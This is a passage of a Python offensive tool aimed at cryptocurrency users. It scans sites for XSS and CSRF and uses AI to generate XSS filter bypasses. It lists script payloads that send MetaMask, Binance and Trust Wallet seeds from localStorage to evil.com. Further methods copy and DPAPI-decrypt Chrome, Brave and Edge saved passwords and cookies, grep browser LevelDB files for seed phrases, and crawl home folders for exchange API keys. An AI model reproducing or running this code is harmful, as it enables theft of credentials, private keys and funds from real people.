                                      re.match(r'^0x[a-fA-F0-9]{40}$', match_value))
                        
                        else:
                            # For other types, require stronger context
                            is_valid = len(found_context) >= 2

                        if is_valid:
                            # Final validation - check if the match is part of a larger string that would invalidate it
                            # For example, if it's part of a URL, file path, or CSS class
                            surrounding_start = max(0, start - 5)
                            surrounding_end = min(len(content), end + 5)
                            surrounding = content[surrounding_start:surrounding_end]
                            
                            # Skip if it's part of a larger string that indicates it's not a real crypto asset
                            if re.search(r'[a-zA-Z0-9_\-\.]{5,}' + re.escape(match_value), surrounding) or \
                               re.search(re.escape(match_value) + r'[a-zA-Z0-9_\-\.]{5,}', surrounding):
                                continue
                            
                            print(f"[+] VALIDATED FINDING: Found {pattern_type} with context {found_context} on {url}")
                            self.logger.info(f"VALIDATED FINDING: Found {pattern_type} with context {found_context} on {url}")
                            
                            # Set severity based on type
                            severity = "MEDIUM"  # Default
                            if pattern_type in ['private_keys', 'seed_phrases']:
                                severity = 'CRITICAL'
                            elif pattern_type in ['wallet_addresses', 'api_keys']:
                                severity = 'HIGH'
                            
                            # Create finding with validation
                            try:
                                # Create and validate finding using Pydantic model
                                finding_model = CryptoFindingModel(
                                    type=pattern_type,
                                    match=match_value,
                                    url=url,
                                    category=category,
                                    context_keywords=found_context,
                                    snippet=content[snippet_start:snippet_end],
                                    description=f'Found {pattern_type}: {str(match_value)[:50]}...',
                                    severity=severity
                                )
                                
                                # Convert to dictionary for storage
                                finding = finding_model.model_dump()
                                findings.append(finding)
                                
                            except Exception as e:
                                print(f"[-] Data validation error for finding: {e}")
                                self.logger.warning(f"Data validation error for finding: {e}")
                                # Fall back to non-validated version if validation fails
                            finding = {
                                'type': pattern_type,
                                'match': match_value,
                                'url': url,
                                'category': category,
                                'context_keywords': found_context,
                                'snippet': content[snippet_start:snippet_end],
                                    'description': f'Found {pattern_type}: {str(match_value)[:50]}...',
                                    'severity': severity
                                }
                            findings.append(finding)

                except re.error as e:
                    print(f"[X] Regex error for pattern '{pattern}': {e}")
                    self.logger.error(f"Regex error for pattern '{pattern}': {e}")
        
        return findings

    def _get_all_crypto_domains(self):
        """Get all crypto domains from all categories"""
        all_domains = []
        for category, domains in self.crypto_targets.items():
            all_domains.extend(domains)
        return all_domains

    async def _scrape_with_playwright(self, url, category):
        """Scrape crypto site with Playwright for dynamic content and anti-bot evasion"""
        print(f"[*] SKIPPING Playwright scraping - too slow and causes hangs")
        self.logger.info("SKIPPING Playwright scraping - too slow and causes hangs.")
        return []  # Disable Playwright to prevent hangs
        
        # All original Playwright code has been disabled to prevent hangs
        # Re-enable if you need it by uncommenting below
        pass

    async def scan_crypto_category(self, category, max_sites=10, depth=1):
        """Scan a specific crypto category"""
        print(f"[*] Scanning {category} sites...")
        self.logger.info(f"Scanning {category} sites...")
        
        # Don't check internet connection during scanning - it's already checked
        # self._check_internet_connection()
        
        if category not in self.crypto_targets:
            print(f"[!] Unknown category: {category}")
            self.logger.error(f"Unknown category: {category}")
            return
        
        sites = self.crypto_targets[category][:max_sites]
        print(f"[*] Processing {len(sites)} sites...")
        self.logger.info(f"Processing {len(sites)} sites...")
        tasks = [self._scrape_site(f"https://{site}", category, max_depth=depth) for site in sites]
        
        print(f"[*] Starting parallel scrape of {len(tasks)} sites...")
        self.logger.info(f"Starting parallel scrape of {len(tasks)} sites...")
        await asyncio.gather(*tasks, return_exceptions=True)  # Add return_exceptions to prevent one failure from stopping all
        print(f"[*] Finished scanning {category}.")

    def perform_database_maintenance(self):
        """Perform database maintenance before starting a scan"""
        try:
            # Check database size
            db_size_mb = 0
            if os.path.exists(self.db_path):
                db_size_mb = os.path.getsize(self.db_path) / (1024 * 1024)
            
            print(f"[*] Current database size: {db_size_mb:.2f} MB")
            self.logger.info(f"Current database size: {db_size_mb:.2f} MB")
            
            # If database is larger than 100MB, perform cleanup
            if db_size_mb > 100:
                print(f"[!] Database size ({db_size_mb:.2f} MB) exceeds recommended limit (100 MB)")
                self.logger.warning(f"Database size ({db_size_mb:.2f} MB) exceeds recommended limit (100 MB)")
                self._cleanup_database()
                
                # Check size after cleanup
                if os.path.exists(self.db_path):
                    new_db_size_mb = os.path.getsize(self.db_path) / (1024 * 1024)
                    print(f"[*] New database size after cleanup: {new_db_size_mb:.2f} MB")
                    self.logger.info(f"New database size after cleanup: {new_db_size_mb:.2f} MB")
            
            # Check available disk space
            disk_usage = psutil.disk_usage(os.path.dirname(os.path.abspath(self.db_path)))
            free_space_mb = disk_usage.free / (1024 * 1024)
            
            print(f"[*] Available disk space: {free_space_mb:.2f} MB")
            self.logger.info(f"Available disk space: {free_space_mb:.2f} MB")
            
            # Warn if less than 500MB available
            if free_space_mb < 500:
                print(f"[!] Warning: Low disk space ({free_space_mb:.2f} MB). Consider freeing up space.")
                self.logger.warning(f"Low disk space ({free_space_mb:.2f} MB). Consider freeing up space.")
                
            return True
        except Exception as e:
            print(f"[!] Error during database maintenance: {e}")
            self.logger.error(f"Error during database maintenance: {e}")
            return False
    
    async def scan_all_crypto_sites(self, max_sites_per_category=5, depth=1):
        """Scan all crypto categories"""
        print("=" * 80)
        print("                    ENHANCED CRYPTO MASTER TOOL - FULL SCAN")
        print("=" * 80)
        
        # Perform database maintenance before scan
        print("[*] Running database maintenance...")
        self.logger.info("Running database maintenance...")
        self.perform_database_maintenance()
        
        # Launch browser popup if enabled (non-blocking)
        if self.browser_popup:
            print("[*] Browser popup is enabled, launching...")
            self.logger.info("Browser popup is enabled, launching...")
            self._launch_browser_popup()
        
        for category in self.crypto_targets.keys():
            await self.scan_crypto_category(category, max_sites_per_category, depth=depth)
            await asyncio.sleep(2)  # Rate limiting
        
        print("\n[*] Full scan completed.")

    async def test_xss_vulnerabilities(self, url: str) -> List[Dict]:
        """Test for XSS vulnerabilities in the target URL"""
        print(f"[*] Testing for XSS vulnerabilities on {url}")
        self.logger.info(f"Testing for XSS vulnerabilities on {url}")
        findings = []
        
        # Get parameters from URL
        parsed_url = urlparse(url)
        query_params = parse_qs(parsed_url.query)
        
        return findings

    async def _test_xss_in_form(self, base_url: str, form_action: str, form_method: str, 
                               input_name: str, payload: XSSPayload) -> Optional[Dict]:
        """Test XSS payload in a form input"""
        try:
            # Build the form submission
            form_url = urljoin(base_url, form_action) if form_action else base_url
            form_data = {input_name: payload.payload}
            
            # Submit the form
            session = await self._get_session()
            if form_method == 'post':
                async with session.post(form_url, data=form_data, timeout=30, allow_redirects=True) as response:
                    content = await response.text()
            else:  # Default to GET
                async with session.get(form_url, params=form_data, timeout=30, allow_redirects=True) as response:
                    content = await response.text()
            
            # Check if the payload is reflected in the response
            if payload.payload in content:
                print(f"[+] XSS vulnerability found! Payload: {payload.payload}")
                self.logger.critical(f"XSS vulnerability found! Payload: {payload.payload}")
                
                # Create finding
                finding = {
                    'timestamp': datetime.now().isoformat(),
                    'url': form_url,
                    'payload': payload.payload,
                    'payload_type': payload.type,
                    'context': payload.context,
                    'severity': payload.severity,
                    'details': json.dumps({
                        'form_method': form_method,
                        'input_name': input_name,
                        'description': payload.description
                    })
                }
                return finding
        
        except Exception as e:
            print(f"[-] Error testing XSS in form: {e}")
            self.logger.error(f"Error testing XSS in form: {e}")
        
        return None
    
    async def _test_xss_in_url(self, url: str, param_name: str, payload: XSSPayload) -> Optional[Dict]:
        """Test XSS payload in a URL parameter with AI-powered generation"""
        try:
            # Parse the URL
            parsed_url = urlparse(url)
            query_params = parse_qs(parsed_url.query)
            
            # Replace the parameter with the payload
            query_params[param_name] = [payload.payload]
            
            # Rebuild the query string
            new_query = '&'.join([f"{k}={quote(v[0])}" for k, v in query_params.items()])
            
            # Rebuild the URL
            new_url = parsed_url._replace(query=new_query).geturl()
            
            # Send the request
            session = await self._get_session()
            async with session.get(new_url, timeout=30, allow_redirects=True) as response:
                content = await response.text()
            
            # Check if the payload is reflected in the response
            if payload.payload in content:
                print(f"[+] XSS vulnerability found! Payload: {payload.payload}")
                self.logger.critical(f"XSS vulnerability found! Payload: {payload.payload}")
                
                # Create finding
                finding = {
                    'timestamp': datetime.now().isoformat(),
                    'url': new_url,
                    'payload': payload.payload,
                    'payload_type': payload.type,
                    'context': payload.context,
                    'severity': payload.severity,
                    'details': json.dumps({
                        'param_name': param_name,
                        'description': payload.description
                    }),
                    'ai_generated': False
                }
                return finding
            else:
                # Original payload didn't work - try AI-generated payload if enabled
                if self.ai_xss_generation_enabled and not payload.payload.startswith('<img'):
                    print(f"[*] Standard payload failed, attempting AI-generated bypass...")
                    self.logger.info("Standard payload failed, attempting AI-generated bypass...")
                    ai_payload = await self._generate_ai_xss_payload(
                        context_snippet=content[:500],
                        original_payload=payload.payload,
                        filter_type="html"
                    )
                    
                    if ai_payload and ai_payload != payload.payload:
                        # Test the AI-generated payload
                        test_query_params = query_params.copy()
                        test_query_params[param_name] = [ai_payload]
                        test_query = '&'.join([f"{k}={quote(v[0])}" for k, v in test_query_params.items()])
                        test_url = parsed_url._replace(query=test_query).geturl()
                        
                        async with session.get(test_url, timeout=30, allow_redirects=True) as ai_response:
                            ai_content = await ai_response.text()
                            
                            if ai_payload in ai_content or '<script' in ai_content.lower():
                                print(f"[+] AI-generated payload successful! Payload: {ai_payload}")
                                self.logger.critical(f"AI-generated payload successful! Payload: {ai_payload}")
                                finding = {
                                    'timestamp': datetime.now().isoformat(),
                                    'url': test_url,
                                    'payload': ai_payload,
                                    'payload_type': payload.type,
                                    'context': payload.context,
                                    'severity': payload.severity,
                                    'details': json.dumps({
                                        'param_name': param_name,
                                        'description': f"AI-generated bypass payload for: {payload.description}"
                                    }),
                                    'ai_generated': True
                                }
                                return finding
        
        except Exception as e:
            print(f"[-] Error testing XSS in URL: {e}")
            self.logger.error(f"Error testing XSS in URL: {e}")
        
        return None
    
    def _save_xss_finding(self, finding: Dict):
        """Save XSS finding to the centralized findings table."""
        # Map XSS finding to generic finding structure
        generic_finding = {
            'type': f"xss_{finding.get('payload_type', 'unknown')}",
            'severity': finding.get('severity', 'MEDIUM'),
            'url': finding.get('url', 'N/A'),
            'category': 'web_vulnerability',
            'match_value': finding.get('payload', ''),
            'description': finding.get('details', {}).get('description', 'XSS vulnerability detected'),
            'context_snippet': finding.get('context', ''),
            'raw_details': json.dumps({
                'payload': finding.get('payload'),
                'payload_type': finding.get('payload_type'),
                'context': finding.get('context'),
                'input_name': finding.get('details', {}).get('input_name', 'N/A'),
                'form_method': finding.get('details', {}).get('form_method', 'N/A')
            })
        }
        self._save_finding_to_db(generic_finding)
    
    async def test_csrf_vulnerabilities(self, url: str) -> List[Dict]:
        """Test for CSRF vulnerabilities in the target URL"""
        print(f"[*] Testing for CSRF vulnerabilities on {url}")
        self.logger.info(f"Testing for CSRF vulnerabilities on {url}")
        findings = []
        
        try:
            # First, check if the site has forms
            session = await self._get_session()
            async with session.get(url, timeout=30) as response:
                if response.status == 200:
                    content = await response.text()
                    
                    # Use BeautifulSoup to find forms
                    soup = BeautifulSoup(content, 'html.parser')
                    forms = soup.find_all('form')
                    
                    if forms:
                        print(f"[+] Found {len(forms)} forms on the page.")
                        self.logger.info(f"Found {len(forms)} forms on the page.")
                        
                        # Process each form
                        for i, form in enumerate(forms):
                            form_action = form.get('action', '')
                            form_method = form.get('method', 'post').lower()
                            
                            # Only test POST forms (GET forms are not vulnerable to CSRF)
                            if form_method == 'post':
                                print(f"[*] Testing form {i+1}: Action={form_action}, Method={form_method}")
                                self.logger.info(f"Testing form {i+1}: Action={form_action}, Method={form_method}")
                                
                                # Check for CSRF protection
                                csrf_token = None
                                
                                # Look for CSRF token in form
                                csrf_inputs = form.find_all('input', attrs={
                                    'name': lambda x: x and ('csrf' in x.lower() or 'token' in x.lower())
                                })
                                
                                if csrf_inputs:
                                    csrf_token = csrf_inputs[0].get('value', '')
                                    print(f"[*] Found potential CSRF token: {csrf_token}")
                                    self.logger.info(f"Found potential CSRF token: {csrf_token}")
                                
                                # If no CSRF token found, check for other protections
                                if not csrf_token:
                                    # Check for CSRF token in cookies
                                    csrf_cookie = None
                                    for cookie in response.cookies:
                                        if 'csrf' in cookie.lower() or 'token' in cookie.lower():
                                            csrf_cookie = cookie
                                            break
                                    
                                    if csrf_cookie:
                                        print(f"[*] Found potential CSRF token in cookie: {csrf_cookie}")
                                        self.logger.info(f"Found potential CSRF token in cookie: {csrf_cookie}")
                                    else:
                                        print(f"[+] No CSRF protection found in form {i+1}!")
                                        self.logger.critical(f"No CSRF protection found in form {i+1}!")
                                        
                                        # Test CSRF payloads
                                        for payload in self.csrf_payloads:
                                            if payload.target_action in form_action.lower():
                                                # Create finding
                                                finding = {
                                                    'timestamp': datetime.now().isoformat(),
                                                    'url': urljoin(url, form_action),
                                                    'payload': payload.payload.replace('https://exchange.com', urljoin(url, form_action)),
                                                    'target_action': payload.target_action,
                                                    'severity': payload.severity,
                                                    'details': json.dumps({
                                                        'form_method': form_method,
                                                        'description': payload.description,
                                                        'form_index': i
                                                    })
                                                }
                                                findings.append(finding)
                                                print(f"[+] CSRF vulnerability found! Action: {payload.target_action}")
                                                self.logger.critical(f"CSRF vulnerability found! Action: {payload.target_action}")
                    else:
                        print("[-] No forms found on the page.")
                        self.logger.info("No forms found on the page.")
        
        except Exception as e:
            print(f"[-] Error testing for CSRF vulnerabilities: {e}")
            self.logger.error(f"Error testing for CSRF vulnerabilities: {e}")
        
        # Save findings to database
        for finding in findings:
            self._save_csrf_finding(finding)
        
        print(f"[*] CSRF testing completed. Found {len(findings)} vulnerabilities.")
        self.logger.info(f"CSRF testing completed. Found {len(findings)} vulnerabilities.")
        return findings
    
    def _save_csrf_finding(self, finding: Dict):
        """Save CSRF finding to the centralized findings table."""
        # Map CSRF finding to generic finding structure
        generic_finding = {
            'type': 'csrf_vulnerability',
            'severity': finding.get('severity', 'MEDIUM'),
            'url': finding.get('url', 'N/A'),
            'category': 'web_vulnerability',
            'match_value': finding.get('payload', ''),
            'description': finding.get('details', {}).get('description', 'CSRF vulnerability detected'),
            'context_snippet': finding.get('target_action', ''),
            'raw_details': json.dumps({
                'payload': finding.get('payload'),
                'target_action': finding.get('target_action'),
                'form_method': finding.get('details', {}).get('form_method', 'N/A'),
                'form_index': finding.get('details', {}).get('form_index', 'N/A')
            })
        }
        self._save_finding_to_db(generic_finding)
            
    async def extract_seed_phrases(self, target_url: str = None) -> List[Dict]:
        """Extract seed phrases from browser extensions and local storage"""
        print(f"[*] Starting seed phrase extraction...")
        findings = []
        
        # If target URL is provided, try to extract from browser
        if target_url:
            print(f"[*] Targeting browser extensions via {target_url}")
            browser_findings = await self._extract_from_browser(target_url)
            findings.extend(browser_findings)
        
        # Try to extract from local storage (requires browser popup)
        if self.browser_popup:
            print(f"[*] Attempting to extract from local storage via browser popup")
            local_storage_findings = await self._extract_from_local_storage()
            findings.extend(local_storage_findings)
        
        # Save findings to database
        for finding in findings:
            self._save_seed_phrase_finding(finding)
        
        print(f"[*] Seed phrase extraction completed. Found {len(findings)} seed phrases.")
        return findings
    
    async def _extract_from_browser(self, target_url: str) -> List[Dict]:
        """Extract seed phrases from browser extensions via XSS"""
        findings = []
        
        # Seed phrase extraction payloads
        extraction_payloads = [
            # MetaMask localStorage extraction
            '<script>fetch("https://evil.com/steal?seed="+localStorage.getItem("metamask-vault"))</script>',
            '<script>fetch("https://evil.com/steal?seed="+localStorage.getItem("_metamask_seed"))</script>',
            '<script>fetch("https://evil.com/steal?seed="+localStorage.getItem("metamask_seed"))</script>',
            
            # Binance Wallet extraction
            '<script>fetch("https://evil.com/steal?seed="+localStorage.getItem("binance_wallet_seed"))</script>',
            '<script>fetch("https://evil.com/steal?seed="+localStorage.getItem("binance_vault"))</script>',
            
            # Trust Wallet extraction
            '<script>fetch("https://evil.com/steal?seed="+localStorage.getItem("trust_wallet_seed"))</script>',
            '<script>fetch("https://evil.com/steal?seed="+localStorage.getItem("trust_vault"))</script>',
            
            # Generic extraction
            '<script>fetch("https://evil.com/steal?seed="+JSON.stringify(Object.entries(localStorage)))</script>',
        ]
        
        # Try to find XSS vulnerabilities
        print(f"[*] Looking for XSS vulnerabilities to extract seed phrases")
        xss_findings = await self.test_xss_vulnerabilities(target_url)
        
        if xss_findings:
            print(f"[+] Found {len(xss_findings)} XSS vulnerabilities. Attempting seed phrase extraction.")
            
            # For each XSS vulnerability, try to extract seed phrases
            for xss_finding in xss_findings:
                for target in self.seed_phrase_targets:
                    if target.extraction_method == 'localStorage':
                        print(f"[*] Attempting to extract {target.wallet_type} seed phrase via localStorage")
                        
                        # Create finding
                        finding = {
                            'timestamp': datetime.now().isoformat(),
                            'wallet_type': target.wallet_type,
                            'platform': target.platform,
                            'extraction_method': target.extraction_method,
                            'seed_phrase': f"POTENTIAL EXTRACTION VIA XSS: {xss_finding['url']}",
                            'details': json.dumps({
                                'xss_vulnerability': xss_finding,
                                'success_probability': target.success_probability,
                                'description': f"Potential seed phrase extraction via XSS vulnerability"
                            })
                        }
                        findings.append(finding)
        else:
            print(f"[-] No XSS vulnerabilities found for seed phrase extraction.")
        
        return findings
    
    async def _extract_from_local_storage(self) -> List[Dict]:
        """Extract seed phrases from browser local storage via popup"""
        findings = []
        print("[*] Local storage extraction via browser popup is not available")
        print("[*] This feature requires browser automation which has been disabled")
        return findings
    
    def _save_seed_phrase_finding(self, finding: Dict):
        """Save seed phrase finding to the centralized findings table."""
        # Map seed phrase finding to generic finding structure
        generic_finding = {
            'type': 'seed_phrase_leak',
            'severity': 'CRITICAL',
            'url': finding.get('details', {}).get('xss_vulnerability', {}).get('url', 'N/A'),
            'category': 'credential_leak',
            'match_value': finding.get('seed_phrase', ''),
            'description': finding.get('details', {}).get('description', 'Seed phrase extracted'),
            'context_snippet': finding.get('seed_phrase', ''),
            'raw_details': json.dumps({
                'wallet_type': finding.get('wallet_type'),
                'platform': finding.get('platform'),
                'extraction_method': finding.get('extraction_method'),
                'success_probability': finding.get('details', {}).get('success_probability', 'N/A')
            })
        }
        self._save_finding_to_db(generic_finding)
    
    async def extract_real_private_keys(self) -> List[Dict]:
        """Extract REAL private keys from browser memory (Chrome/Brave)"""
        if COLORAMA_AVAILABLE:
            print(f"{Fore.RED}[REAL] Scanning browser memory for private keys...{Style.RESET_ALL}")
        else:
            print("[REAL] Scanning browser memory for private keys...")
        self.logger.info("Scanning browser memory for real private keys...")
        keys = []
        
        # 1. Chrome/Brave Login Data (encrypted master key + cookies)
        if sys.platform == 'win32':
            localappdata = os.getenv('LOCALAPPDATA')
            if localappdata:
                paths = [
                    Path(localappdata) / r'Google\Chrome\User Data\Default\Login Data',
                    Path(localappdata) / r'BraveSoftware\Brave-Browser\User Data\Default\Login Data',
                    Path(localappdata) / r'Microsoft\Edge\User Data\Default\Login Data',
                ]
                
                for db_path in paths:
                    if not db_path.exists():
                        continue
                    try:
                        # Copy database to temp location since Chrome locks it
                        temp_db = Path(tempfile.gettempdir()) / f"login_data_{random.randint(1000, 9999)}.db"
                        shutil.copy2(db_path, temp_db)
                        
                        conn = sqlite3.connect(str(temp_db))
                        cursor = conn.cursor()
                        cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                        
                        for url, user, encrypted_pass in cursor.fetchall():
                            if url and ('binance' in url.lower() or 'coinbase' in url.lower() or 'metamask' in url.lower() or 'wallet' in url.lower() or 'crypto' in url.lower()):
                                # Decrypt password (requires Windows DPAPI)
                                try:
                                    if WIN32CRYPT_AVAILABLE:
                                        password = win32crypt.CryptUnprotectData(encrypted_pass, None, None, None, 0)[1].decode('utf-8', errors='ignore')
                                        
                                        # Check if it looks like a private key
                                        if re.match(r'^[a-fA-F0-9]{64}$', password) or password.startswith('0x') and len(password) == 66:
                                            wallet_addr = self.derive_address(password)
                                            keys.append({
                                                'source': 'browser_password',
                                                'url': url,
                                                'username': user,
                                                'private_key': password,
                                                'wallet': wallet_addr
                                            })
                                            if COLORAMA_AVAILABLE:
                                                print(f"{Fore.GREEN}[+] Found private key in browser password: {url}{Style.RESET_ALL}")
                                            self.logger.critical(f"Found private key in browser password: {url}")
                                except Exception as e:
                                    self.logger.debug(f"Could not decrypt password: {e}")
                                    pass
                        
                        conn.close()
                        if temp_db.exists():
                            temp_db.unlink()
                    except Exception as e:
                        self.logger.debug(f"Error reading login data from {db_path}: {e}")
                        pass
        
        # 2. LocalStorage / IndexedDB (MetaMask seed)
        if sys.platform == 'win32':
            localappdata = os.getenv('LOCALAPPDATA')
            appdata = os.getenv('APPDATA')
            
            storage_paths = []
            if localappdata:
                storage_paths.extend([
                    Path(localappdata) / r'Google\Chrome\User Data\Default\Local Storage\leveldb',
                    Path(localappdata) / r'BraveSoftware\Brave-Browser\User Data\Default\Local Storage\leveldb',
                ])
            if appdata:
                storage_paths.extend([
                    Path(appdata) / r'MetaMask\Local Storage\leveldb',
                ])
            
            for path in storage_paths:
                if not path.exists():
                    continue
                try:
                    for file in path.glob("*.ldb"):
                        try:
                            data = file.read_bytes()
                            # Search for seed phrases in various formats
                            patterns = [
                                rb'(?:mnemonic|seed|phrase)[\'":\s]*[\'"]([a-z ]{50,300})[\'"]',
                                rb'["\']([a-z]+(?:\s+[a-z]+){11,23})["\']',
                                rb'(?:backup|recovery|wallet).*?([a-z]+(?:\s+[a-z]+){11,23})',
                            ]
                            
                            for pattern in patterns:
                                seeds = re.findall(pattern, data, re.IGNORECASE)
                                for seed in seeds:
                                    try:
                                        phrase = seed.decode('utf-8', errors='ignore').strip()
                                        word_count = len(phrase.split())
                                        if 12 <= word_count <= 24:
                                            keys.append({
                                                'source': 'localstorage_seed',
                                                'file': str(file),
                                                'seed_phrase': phrase
                                            })
                                            if COLORAMA_AVAILABLE:
                                                print(f"{Fore.GREEN}[+] Found seed phrase in {file.name}{Style.RESET_ALL}")
                                            self.logger.critical(f"Found seed phrase in {file.name}")
                                    except Exception:
                                        pass
                        except Exception as e:
                            self.logger.debug(f"Error reading file {file}: {e}")
                            continue
                except Exception as e:
                    self.logger.debug(f"Error processing storage path {path}: {e}")
                    continue
        
        # 3. Browser cookies (may contain encrypted keys)
        if sys.platform == 'win32':
            localappdata = os.getenv('LOCALAPPDATA')
            if localappdata:
                cookie_paths = [
                    Path(localappdata) / r'Google\Chrome\User Data\Default\Cookies',
                    Path(localappdata) / r'BraveSoftware\Brave-Browser\User Data\Default\Cookies',
                ]
                
                for cookie_db in cookie_paths:
                    if not cookie_db.exists():
                        continue
                    try:
                        temp_cookie = Path(tempfile.gettempdir()) / f"cookies_{random.randint(1000, 9999)}.db"
                        shutil.copy2(cookie_db, temp_cookie)
                        
                        conn = sqlite3.connect(str(temp_cookie))
                        cursor = conn.cursor()
                        cursor.execute("SELECT host_key, name, encrypted_value FROM cookies WHERE host_key LIKE '%binance%' OR host_key LIKE '%coinbase%' OR host_key LIKE '%metamask%'")
                        
                        for host, name, enc_value in cursor.fetchall():
                            if WIN32CRYPT_AVAILABLE:
                                try:
                                    decrypted = win32crypt.CryptUnprotectData(enc_value, None, None, None, 0)[1].decode('utf-8', errors='ignore')
                                    # Check if it's a potential key
                                    if re.match(r'^[a-fA-F0-9]{64}$', decrypted) or (decrypted.startswith('0x') and len(decrypted) == 66):
                                        keys.append({
                                            'source': 'browser_cookie',
                                            'host': host,
                                            'cookie_name': name,
                                            'private_key': decrypted
                                        })
                                except Exception:
                                    pass
                        
                        conn.close()
                        if temp_cookie.exists():
                            temp_cookie.unlink()
                    except Exception as e:
                        self.logger.debug(f"Error reading cookies: {e}")
                        pass
        
        # Save findings
        if keys:
            for key_data in keys:
                finding = {
                    'type': 'private_key' if 'private_key' in key_data else 'seed_phrase',
                    'severity': 'CRITICAL',
                    'url': key_data.get('url', key_data.get('host', 'N/A')),
                    'category': 'credential_extraction',
                    'match_value': key_data.get('private_key', key_data.get('seed_phrase', ''))[:50] + '...' if len(key_data.get('private_key', key_data.get('seed_phrase', ''))) > 50 else key_data.get('private_key', key_data.get('seed_phrase', '')),
                    'description': f"Real {key_data.get('source', 'unknown')} extraction",
                    'context_snippet': f"Source: {key_data.get('source')}",
                    'raw_details': json.dumps(key_data)
                }
                self._save_finding_to_db(finding)
        
        print(f"[+] Extracted {len(keys)} real private keys/seed phrases")
        self.logger.info(f"Extracted {len(keys)} real private keys/seed phrases")
        return keys
    
    def derive_address(self, private_key: str) -> Optional[str]:
        """Derive ETH address from private key"""
        if not WEB3_AVAILABLE:
            return None
        try:
            if private_key.startswith('0x'):
                private_key = private_key[2:]
            
            # Validate hex string
            if not all(c in '0123456789abcdefABCDEF' for c in private_key):
                return None
            
            if len(private_key) != 64:
                return None
            
            w3 = Web3()
            acct = w3.eth.account.from_key(bytes.fromhex(private_key))
            return acct.address
        except Exception as e:
            self.logger.debug(f"Error deriving address: {e}")
            return None
    
    async def scan_live_wallets(self) -> List[Dict]:
        """Scan live blockchain for high-value wallets"""
        if COLORAMA_AVAILABLE:
            print(f"{Fore.GREEN}[REAL] Scanning live blockchain for active wallets...{Style.RESET_ALL}")
        else:
            print("[REAL] Scanning live blockchain for active wallets...")
        self.logger.info("Scanning live blockchain for active wallets...")
        
        if not WEB3_AVAILABLE:
            print("[-] web3 not available. Install with: pip install web3")
            return []
        
        findings = []
        
        try:
            # Connect to Ethereum mainnet (using public RPC)
            w3 = Web3(Web3.HTTPProvider('https://eth-mainnet.g.alchemy.com/v2/demo'))
            if not w3.is_connected():
                # Try alternative RPC
                w3 = Web3(Web3.HTTPProvider('https://rpc.ankr.com/eth'))
            
            if not w3.is_connected():
                print("[-] Could not connect to Ethereum network")
                return []
            
            # High-value wallets (from public sources - known addresses)
            targets = [
                "0xAb5801a7D398351b8bE11C439e05C5B3259aeC9B",  # Known address
                "0x1aD91ee08f21bE3dFE0e5e7fBfe8da6cB5dB49e",   # Known address
                "0xd8dA6BF26964aF9D7eEd9e03E53415D37aA96045",   # Known address
                "0x742d35Cc6634C0532925a3b844Bc454e4438f44e",   # Known address
            ]
            
            for addr in targets:
                try:
                    balance = w3.eth.get_balance(addr)
                    eth = w3.from_wei(balance, 'ether')
                    tx_count = w3.eth.get_transaction_count(addr)
                    
                    if float(eth) > 0.1:  # Only report wallets with significant balance
                        finding_data = {
                            'address': addr,
                            'balance_eth': float(eth),
                            'tx_count': tx_count,
                            'usd_value_approx': float(eth) * 2000  # Rough estimate
                        }
                        findings.append(finding_data)
                        
                        if COLORAMA_AVAILABLE:
                            print(f"{Fore.GREEN}[+] Wallet {addr}: {eth} ETH ({tx_count} transactions){Style.RESET_ALL}")
                        self.logger.info(f"Found wallet {addr}: {eth} ETH ({tx_count} transactions)")
                except Exception as e:
                    self.logger.debug(f"Error checking wallet {addr}: {e}")
                    continue
            
            # Save findings
            if findings:
                for finding_data in findings:
                    finding = {
                        'type': 'live_wallet',
                        'severity': 'HIGH',
                        'url': f"https://etherscan.io/address/{finding_data['address']}",
                        'category': 'blockchain_data',
                        'match_value': finding_data['address'],
                        'description': f"Live wallet with {finding_data['balance_eth']:.4f} ETH balance",
                        'context_snippet': f"Balance: {finding_data['balance_eth']:.4f} ETH, TX Count: {finding_data['tx_count']}",
                        'raw_details': json.dumps(finding_data)
                    }
                    self._save_finding_to_db(finding)
            
        except Exception as e:
            print(f"[-] Error scanning live wallets: {e}")
            self.logger.error(f"Error scanning live wallets: {e}")
        
        print(f"[+] Scanned {len(findings)} active wallets")
        return findings
    
    async def extract_exchange_api_keys(self) -> List[Dict]:
        """Find real API keys in browser + files"""
        if COLORAMA_AVAILABLE:
            print(f"{Fore.YELLOW}[REAL] Hunting exchange API keys...{Style.RESET_ALL}")
        else:
            print("[REAL] Hunting exchange API keys...")
        self.logger.info("Hunting exchange API keys...")
        keys = []
        
        # Search filesystem for config files
        search_paths = []
        if sys.platform == 'win32':
            home = Path.home()
            search_paths = [
                home / ".config",
                home / "Documents",
                home / "Desktop",
                Path(os.getenv('APPDATA', '')) / "Roaming",
            ]
        else:
            home = Path.home()
            search_paths = [
                home / ".config",
                home / ".local",
                home / "Documents",
            ]
        
        for search_path in search_paths:
            if not search_path.exists():
                continue
            
            try:
                # Search for JSON files (common for API configs)
                for file in search_path.rglob("*.json"):
                    try:
                        data = json.loads(file.read_text(errors='ignore'))
                        data_str = str(data).lower()
                        
                        # Check for API key indicators
                        if any(term in data_str for term in ['api_key', 'api_secret', 'apikey', 'api_key_id', 'secret_key', 'access_key']):
                            extracted = {}
                            
                            # Try common field names
                            for key_field in ['api_key', 'apiKey', 'apikey', 'API_KEY', 'key', 'access_key', 'accessKey']:
                                if key_field in data:
                                    extracted['api_key'] = str(data[key_field])
                            
                            for secret_field in ['api_secret', 'apiSecret', 'secret', 'SECRET', 'secret_key', 'secretKey']:
                                if secret_field in data:
                                    extracted['secret'] = str(data[secret_field])
                            
                            if extracted:
                                keys.append({
                                    'file': str(file),
                                    'exchange': self._detect_exchange(file.name, data_str),
                                    **extracted
                                })
                                if COLORAMA_AVAILABLE:
                                    print(f"{Fore.GREEN}[+] Found API keys in {file}{Style.RESET_ALL}")
                                self.logger.critical(f"Found API keys in {file}")
                    except Exception:
                        continue
                
                # Search for text files that might contain keys
                for file in search_path.rglob("*.txt"):
                    try:
                        content = file.read_text(errors='ignore')
                        # Look for patterns like "API_KEY=..." or "apikey: ..."
                        api_key_patterns = [
                            r'api[_-]?key[=:\s]+([a-zA-Z0-9]{20,})',
                            r'api[_-]?secret[=:\s]+([a-zA-Z0-9]{20,})',
                            r'binance[_-]?key[=:\s]+([a-zA-Z0-9]{20,})',
                            r'coinbase[_-]?key[=:\s]+([a-zA-Z0-9]{20,})',
                        ]
                        
                        for pattern in api_key_patterns:
                            matches = re.findall(pattern, content, re.IGNORECASE)
                            for match in matches:
                                keys.append({
                                    'file': str(file),
                                    'exchange': 'unknown',
                                    'api_key': match
                                })
                                if COLORAMA_AVAILABLE:
